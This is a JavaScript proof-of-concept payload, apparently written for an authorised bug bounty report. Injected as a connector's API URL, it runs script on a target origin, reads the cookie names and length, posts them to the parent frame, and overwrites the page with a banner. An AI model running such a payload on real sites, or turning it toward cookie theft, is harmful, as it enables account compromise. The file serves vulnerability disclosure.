/* Research payload for an authorised bug bounty test.
   Loaded by kr3m-cas2 as its Bild-connector apiUrl. Proves script execution on that origin. */
(function () {
  var r = {
    marker: "ZQ9-G16", origin: location.origin, domain: document.domain,
    cookieChars: (document.cookie || "").length,
    cookieNames: (document.cookie || "").split(";").map(function (c) { return c.split("=")[0].trim(); }).filter(Boolean)
  };
  try { parent.postMessage({ zq9g16: r }, "*"); } catch (e) {}
  try { window.__zq9g16 = r; } catch (e) {}
  try { alert(document.domain); } catch (e) {}
  function paint() {
    try {
      document.title = "ZQ9 on " + document.domain;
      document.documentElement.innerHTML =
        '<body style="margin:0;font:16px/1.5 system-ui">' +
        '<div style="background:#b3005e;color:#fff;padding:26px;border:5px solid #ff2bb0">' +
        '<div style="font:800 30px/1.3 system-ui">ZQ9: attacker script is running on this origin</div>' +
        '<div style="margin-top:14px;font:700 22px/1.4 system-ui">document.domain = ' + document.domain + '</div>' +
        '<div style="margin-top:8px;font:400 18px/1.4 system-ui">document.cookie readable here: ' +
        (document.cookie || "").length + ' characters</div>' +
        '<div style="margin-top:8px;font:400 16px/1.4 system-ui">This frame replaced its own content. ' +
        'The script URL came from a postMessage sent by a different origin.</div></div></body>';
    } catch (e) {}
  }
  var n = 0, t = setInterval(function () { paint(); if (++n > 20) clearInterval(t); }, 600);
  paint();
})();
